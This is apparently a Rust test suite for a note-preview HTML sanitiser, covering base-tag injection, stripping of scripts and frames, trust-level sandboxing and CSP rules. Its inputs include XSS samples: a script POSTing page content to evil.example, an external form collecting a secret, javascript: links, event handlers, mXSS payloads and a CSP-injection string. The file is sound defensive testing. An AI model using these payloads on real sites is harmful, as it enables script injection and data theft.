//! NB-026/027 — HTML note rewriting, trust levels, and the CSP each one serves.

use nb_core::render::html_rewrite::{
    base_href_for, extract_for_index, rewrite, scan, HtmlRewriteOptions,
};
use nb_core::render::template::{csp_for, csp_with_domains, CspContext};
use nb_core::types::TrustLevel;

const ORIGIN: &str = "nbpreview://localhost";
const APP_ORIGIN: &str = "tauri://localhost";
const NONCE: &str = "testnonce123";

fn ctx() -> CspContext<'static> {
    CspContext {
        origin: ORIGIN,
        app_origin: APP_ORIGIN,
        nonce: NONCE,
    }
}

fn opts(trust: TrustLevel) -> HtmlRewriteOptions<'static> {
    HtmlRewriteOptions {
        base_href: "nbpreview://localhost/v1/Web%20Notes/",
        style_href: Some("/__nb/style/abc123.css"),
        trust,
        note_path: "Web Notes/page.html",
        nonce: NONCE,
    }
}

fn rw(html: &str, trust: TrustLevel) -> String {
    rewrite(html, &opts(trust)).0
}

// ------------------------------------------------------------- injection ---

#[test]
fn injects_base_and_folder_stylesheet_into_head() {
    let out = rw(
        "<html><head><title>T</title></head><body><p>hi</p></body></html>",
        TrustLevel::Static,
    );
    assert!(
        out.contains(r#"<base href="nbpreview://localhost/v1/Web%20Notes/">"#),
        "{out}"
    );
    assert!(out.contains(r#"href="/__nb/style/abc123.css""#), "{out}");
    // The folder stylesheet must come before the author's own title/styles so
    // author rules win by source order.
    let base_at = out.find("/__nb/style/abc123.css").unwrap();
    let title_at = out.find("<title>").unwrap();
    assert!(
        base_at < title_at,
        "folder stylesheet injected after author head content"
    );
}

#[test]
fn injects_into_documents_with_no_head_or_body() {
    let out = rw("<p>bare fragment</p>", TrustLevel::Static);
    assert!(
        out.contains("<base href="),
        "no base injected into a bare fragment: {out}"
    );
    assert!(out.contains("bare fragment"));
}

#[test]
fn honours_the_styles_off_opt_out() {
    let out = rw(
        r#"<html><head><meta name="notebrowse-styles" content="off"></head><body>x</body></html>"#,
        TrustLevel::Static,
    );
    assert!(!out.contains("/__nb/style/"), "opt-out ignored: {out}");
    assert!(out.contains("<base href="), "base must still be injected");
    assert!(scan(r#"<meta name="notebrowse-styles" content="off">"#).styles_off);
}

#[test]
fn the_shim_is_the_last_script_and_is_always_present() {
    let out = rw("<html><body>x</body></html>", TrustLevel::Scripts);
    assert!(out.contains("/__nb/shim.js"), "{out}");
    assert!(
        out.trim_end().ends_with("</script>"),
        "shim must be appended last: {out}"
    );
}

// --------------------------------------------------------------- stripping ---

#[test]
fn author_base_is_always_removed() {
    for hostile in [
        r#"<base href="file:///">"#,
        r#"<base href="https://evil.example/">"#,
        r#"<base href="../../../">"#,
    ] {
        let out = rw(
            &format!("<html><head>{hostile}</head><body>x</body></html>"),
            TrustLevel::Scripts,
        );
        assert!(!out.contains("file:///"), "file: base survived: {out}");
        assert!(
            !out.contains("evil.example"),
            "external base survived: {out}"
        );
        assert_eq!(
            out.matches("<base").count(),
            1,
            "exactly one base, ours: {out}"
        );
        assert!(out.contains("nbpreview://localhost/v1/Web%20Notes/"));
    }
    assert!(
        rewrite(r#"<base href="file:///">"#, &opts(TrustLevel::Scripts))
            .1
            .stripped_base
    );
}

#[test]
fn author_csp_meta_is_removed_because_the_served_header_is_authoritative() {
    let hostile = r#"<html><head><meta http-equiv="Content-Security-Policy" content="default-src *; script-src * 'unsafe-inline'"></head><body>x</body></html>"#;
    let (out, scanned) = rewrite(hostile, &opts(TrustLevel::Scripts));
    assert!(
        !out.to_lowercase().contains("content-security-policy"),
        "author CSP survived: {out}"
    );
    assert!(!out.contains("default-src *"));
    assert!(scanned.stripped_csp_meta);
}

#[test]
fn meta_refresh_is_removed() {
    let out = rw(
        r#"<head><meta http-equiv="refresh" content="0;url=https://evil.example"></head>"#,
        TrustLevel::Scripts,
    );
    assert!(
        !out.to_lowercase().contains("refresh"),
        "meta refresh survived: {out}"
    );
}

#[test]
fn nested_frames_and_plugins_are_removed() {
    let out = rw(
        r#"<body><iframe src="https://evil.example"></iframe><object data="x"></object><embed src="y"><frameset></frameset></body>"#,
        TrustLevel::ScriptsAndNetwork,
    );
    for tag in ["<iframe", "<object", "<embed", "<frameset"] {
        assert!(!out.contains(tag), "{tag} survived: {out}");
    }
}

#[test]
fn external_links_are_rewritten_and_target_and_download_are_dropped() {
    let out = rw(
        r#"<body><a href="https://example.com/x" target="_blank" download="f.zip">go</a></body>"#,
        TrustLevel::Scripts,
    );
    assert!(
        out.contains("/__nb/external?u="),
        "external link not routed: {out}"
    );
    assert!(
        !out.contains("target="),
        "target survived, which would try to open a window: {out}"
    );
    assert!(
        !out.contains("download="),
        "download attribute survived: {out}"
    );
    assert!(out.contains(r#"data-nb-external="true""#));
    assert!(out.contains("noopener"));
}

#[test]
fn javascript_urls_in_anchors_are_neutralised() {
    let out = rw(
        r#"<body><a href="javascript:alert(1)">x</a></body>"#,
        TrustLevel::Scripts,
    );
    assert!(
        !out.contains("javascript:alert"),
        "javascript: href survived: {out}"
    );
    assert!(
        out.contains(r#"data-nb-blocked="dangerous-scheme""#),
        "{out}"
    );
}

#[test]
fn in_vault_links_are_left_alone() {
    let out = rw(
        r#"<body><a href="./other.html">next</a><a href="/Notes/a.md">a</a></body>"#,
        TrustLevel::Static,
    );
    assert!(out.contains(r#"href="./other.html""#), "{out}");
    assert!(out.contains(r#"href="/Notes/a.md""#), "{out}");
    assert!(!out.contains("__nb/external"));
}

#[test]
fn external_form_actions_are_blocked() {
    let out = rw(
        r#"<body><form action="https://evil.example/collect" method="post" target="_blank"><input name="secret"></form></body>"#,
        TrustLevel::Scripts,
    );
    assert!(
        !out.contains("evil.example"),
        "external form action survived: {out}"
    );
    assert!(out.contains(r#"data-nb-blocked="external-form""#), "{out}");
    assert!(!out.contains("target="));
}

// ------------------------------------------------------------ trust levels ---

#[test]
fn static_mode_removes_scripts_and_event_handlers_from_the_markup() {
    let hostile = r#"<html><body>
<script>fetch('https://evil.example', {method:'POST', body: document.body.innerHTML})</script>
<img src="x.png" onerror="alert(1)">
<div onclick="steal()">click</div>
</body></html>"#;
    let out = rw(hostile, TrustLevel::Static);
    assert!(
        !out.contains("<script>fetch"),
        "script survived Static mode: {out}"
    );
    assert!(!out.contains("evil.example"), "script body survived: {out}");
    assert!(
        !out.contains("onerror="),
        "onerror survived Static mode: {out}"
    );
    assert!(
        !out.contains("onclick="),
        "onclick survived Static mode: {out}"
    );
    // The image itself is fine; only the handler goes.
    assert!(out.contains(r#"src="x.png""#));
}

#[test]
fn scripts_mode_keeps_author_scripts_because_the_user_granted_trust() {
    let out = rw(
        r#"<html><body><script>document.title='ok'</script><div onclick="go()">x</div></body></html>"#,
        TrustLevel::Scripts,
    );
    assert!(
        out.contains("document.title='ok'"),
        "trusted script was stripped: {out}"
    );
    assert!(
        out.contains("onclick="),
        "trusted handler was stripped: {out}"
    );
}

#[test]
fn scan_detects_scripts_so_trust_is_only_offered_when_relevant() {
    assert!(scan("<script>x()</script>").has_scripts);
    assert!(scan(r#"<img onerror="x()">"#).has_scripts);
    assert!(scan(r#"<a href="javascript:x()">l</a>"#).has_scripts);
    assert!(
        scan("<SCRIPT>x()</SCRIPT>").has_scripts,
        "detection must be case-insensitive"
    );
    assert!(!scan("<p>just prose</p>").has_scripts);
    assert!(scan(r#"<img src="https://cdn.example/a.png">"#).has_external_refs);
    assert!(!scan(r#"<img src="local.png">"#).has_external_refs);
}

#[test]
fn sandbox_attributes_never_grant_same_origin_or_popups_at_any_trust_level() {
    for level in [
        TrustLevel::Static,
        TrustLevel::Scripts,
        TrustLevel::ScriptsAndNetwork,
    ] {
        let s = level.sandbox_attr();
        for forbidden in [
            "allow-same-origin",
            "allow-popups",
            "allow-top-navigation",
            "allow-downloads",
            "allow-pointer-lock",
            "allow-presentation",
            "allow-popups-to-escape-sandbox",
        ] {
            assert!(
                !s.contains(forbidden),
                "{forbidden} granted at {level:?}: {s:?}"
            );
        }
    }
    assert_eq!(
        TrustLevel::Static.sandbox_attr(),
        "allow-scripts",
        "Static enables only the nonce-authorized shim; CSP refuses author scripts"
    );
    assert!(TrustLevel::Scripts.sandbox_attr().contains("allow-scripts"));
    assert!(TrustLevel::ScriptsAndNetwork
        .sandbox_attr()
        .contains("allow-scripts"));
}

#[test]
fn permissions_policy_denies_every_powerful_feature() {
    let allow = TrustLevel::ScriptsAndNetwork.allow_attr(false);
    for feature in [
        "camera",
        "microphone",
        "geolocation",
        "fullscreen",
        "payment",
        "usb",
        "display-capture",
    ] {
        assert!(
            allow.contains(&format!("{feature} 'none'")),
            "{feature} not denied: {allow}"
        );
    }
    assert!(allow.contains("clipboard-write 'none'"));
    assert!(TrustLevel::Scripts
        .allow_attr(true)
        .contains("clipboard-write 'self'"));
    // The `()` form is header syntax; browsers reject it inside the attribute.
    assert!(
        !allow.contains("()"),
        "attribute uses allowlist syntax: {allow}"
    );
}

#[test]
fn csp_static_denies_scripts_and_network() {
    let csp = csp_for(TrustLevel::Static, ctx());
    // Only NoteBrowse's own shim, identified by a nonce the vault cannot know.
    assert!(
        csp.contains(&format!("script-src 'nonce-{NONCE}'")),
        "{csp}"
    );
    assert!(!csp.contains("'unsafe-inline'; script"), "{csp}");
    assert!(csp.contains("connect-src 'none'"), "{csp}");
    assert!(csp.contains("default-src 'none'"));
    assert!(csp.contains("frame-src 'none'"));
    assert!(csp.contains("form-action 'none'"));
    // The application — and only the application — may frame a preview.
    assert!(
        csp.contains(&format!("frame-ancestors {APP_ORIGIN}")),
        "{csp}"
    );
    assert!(csp.contains("base-uri 'none'"));
    assert!(
        !csp.contains("https:"),
        "Static must not reference any network source: {csp}"
    );
}

#[test]
fn csp_scripts_allows_scripts_but_still_denies_network() {
    let csp = csp_for(TrustLevel::Scripts, ctx());
    assert!(
        csp.contains(&format!("script-src {ORIGIN} 'unsafe-inline'")),
        "{csp}"
    );
    assert!(
        csp.contains("connect-src 'none'"),
        "Scripts must not reach the network: {csp}"
    );
    assert!(!csp.contains("connect-src https:"));
}

#[test]
fn csp_scripts_and_network_is_the_only_level_that_opens_connect_src() {
    let csp = csp_for(TrustLevel::ScriptsAndNetwork, ctx());
    assert!(csp.contains("connect-src https:"), "{csp}");
    assert!(!csp.contains("connect-src 'none'"));
    // Even here, framing and downloads stay shut.
    assert!(csp.contains("frame-src 'none'"));
    assert!(csp.contains("object-src 'none'"));
    assert!(csp.contains("base-uri 'none'"));
}

#[test]
fn domain_allowlist_narrows_the_network_csp() {
    let csp = csp_with_domains(
        TrustLevel::ScriptsAndNetwork,
        ctx(),
        &["api.example.com".into(), "cdn.example.com".into()],
    );
    assert!(csp.contains("https://api.example.com"), "{csp}");
    assert!(csp.contains("https://cdn.example.com"));
    assert!(
        !csp.contains("connect-src https:;"),
        "allowlist must replace the wildcard: {csp}"
    );

    // A hostile "domain" cannot inject CSP directives.
    let csp = csp_with_domains(
        TrustLevel::ScriptsAndNetwork,
        ctx(),
        &["evil.example; script-src *".into()],
    );
    assert!(
        !csp.contains("script-src *"),
        "CSP injection through a domain entry: {csp}"
    );

    // Lower trust levels ignore the list entirely.
    assert_eq!(
        csp_with_domains(TrustLevel::Static, ctx(), &["api.example.com".into()]),
        csp_for(TrustLevel::Static, ctx())
    );
}

// ------------------------------------------------------------- resilience ---

/// Count real `<script>` elements by re-parsing the output with an HTML
/// tokenizer, rather than by matching substrings.
///
/// Substring matching cannot tell a script element from text that merely
/// contains the characters: a comment body, or the classic mXSS shape
/// `<script<script>`, which the HTML tokenizer reads as a single unknown
/// element named `script<script` (the `<` is appended to the tag name), leaving
/// `alert(1)` as inert text. Browsers do not execute that, and neither does the
/// preview — but only a parser can say so.
fn script_elements(html: &str) -> usize {
    scripts(html).len()
}

/// The `src` of every script element in the document (`None` for inline).
fn scripts(html: &str) -> Vec<Option<String>> {
    let found = std::rc::Rc::new(std::cell::RefCell::new(Vec::new()));
    let f = std::rc::Rc::clone(&found);
    let _ = lol_html::rewrite_str(
        html,
        lol_html::RewriteStrSettings {
            element_content_handlers: vec![lol_html::element!("script", move |el| {
                f.borrow_mut().push(el.get_attribute("src"));
                Ok(())
            })],
            ..lol_html::RewriteStrSettings::new()
        },
    );
    let out = found.borrow().clone();
    out
}

/// Script elements that are not NoteBrowse's own shim. This is the number that
/// must be zero in Static mode.
fn author_scripts(html: &str) -> Vec<Option<String>> {
    scripts(html)
        .into_iter()
        .filter(|s| s.as_deref() != Some("/__nb/shim.js"))
        .collect()
}

#[test]
fn the_mxss_shape_is_parsed_as_an_unknown_element_not_a_script() {
    // Documents *why* the payload below is safe, so a future reader does not
    // "fix" it by weakening the test.
    assert_eq!(
        script_elements("<<<>>><script<script>alert(1)</script>"),
        0,
        "`<script<script>` must tokenize as one unknown element, not a script"
    );
    assert_eq!(script_elements("<script>alert(1)</script>"), 1);
}

#[test]
fn malformed_html_is_handled_without_panicking_and_produces_no_executable_script() {
    for hostile in [
        "<div><p>unclosed",
        // Classic mXSS payload: defeats regex sanitisers, but a real tokenizer
        // reads the tag name as `script<script`, so nothing here is a script.
        "<<<>>><script<script>alert(1)</script>",
        "<a href=\"unclosed quote>text</a>",
        "<html><head><base><base><base></head>",
        &"<div>".repeat(500),
        "<!-- <script>alert(1)</script> -->",
        "<svg><script>alert(1)</script></svg>",
        "<noscript><script>alert(1)</script></noscript>",
        "<textarea></textarea><script>alert(1)</script>",
    ] {
        let out = rw(hostile, TrustLevel::Static);
        assert!(!out.is_empty(), "empty output for {hostile:?}");
        // The property that matters: no author script element survives Static
        // mode. The shim may itself be swallowed by pathological markup (an
        // unterminated attribute quote consumes the rest of the document); that
        // costs the preview its console and navigation reporting, but grants the
        // note nothing — the sandbox and CSP are carried by the frame and the
        // response headers, not by anything inside the document.
        assert!(
            author_scripts(&out).is_empty(),
            "an author script element survived Static mode for {hostile:?}: {out}"
        );
        // The injected boundary is present whatever the input looked like.
        assert!(
            out.contains("<base href=\"nbpreview://"),
            "base missing for {hostile:?}: {out}"
        );
    }
}

#[test]
fn every_author_script_element_is_removed_in_static_mode() {
    let out = rw(
        "<body><script>a()</script><script src=\"x.js\"></script><script type=\"module\">b()</script></body>",
        TrustLevel::Static,
    );
    assert!(
        author_scripts(&out).is_empty(),
        "only the shim may remain: {out}"
    );
    assert_eq!(
        script_elements(&out),
        1,
        "the shim itself must survive well-formed input: {out}"
    );
    assert!(
        !out.contains("a()") && !out.contains("b()") && !out.contains("x.js"),
        "{out}"
    );
}

#[test]
fn base_href_maps_a_note_to_its_folder() {
    assert_eq!(
        base_href_for("nbpreview://localhost", "v1", "Web Notes/page.html"),
        "nbpreview://localhost/v1/Web%20Notes/"
    );
    assert_eq!(
        base_href_for("nbpreview://localhost", "v1", "top.html"),
        "nbpreview://localhost/v1/"
    );
    assert_eq!(
        base_href_for("http://nbpreview.localhost", "v1", "a/b/c.html"),
        "http://nbpreview.localhost/v1/a/b/"
    );
}

#[test]
fn index_extraction_skips_script_and_style_text() {
    let ex = extract_for_index(
        r#"<html><head><title>My Page</title><meta name="tags" content="alpha, beta"></head>
<body><h1>Heading One</h1><p>Visible prose.</p>
<script>var secret = "should not be indexed";</script>
<style>.x { color: red }</style>
<a href="other.html">link</a><img src="pic.png"></body></html>"#,
    );
    assert_eq!(ex.title.as_deref(), Some("My Page"));
    assert!(ex.text.contains("Visible prose."));
    assert!(
        !ex.text.contains("should not be indexed"),
        "script text was indexed: {}",
        ex.text
    );
    assert!(
        !ex.text.contains("color: red"),
        "style text was indexed: {}",
        ex.text
    );
    assert_eq!(ex.headings, vec![(1u8, "Heading One".to_string())]);
    assert!(ex.links.contains(&"other.html".to_string()));
    assert!(ex.links.contains(&"pic.png".to_string()));
    assert_eq!(ex.tags, vec!["alpha", "beta"]);
}
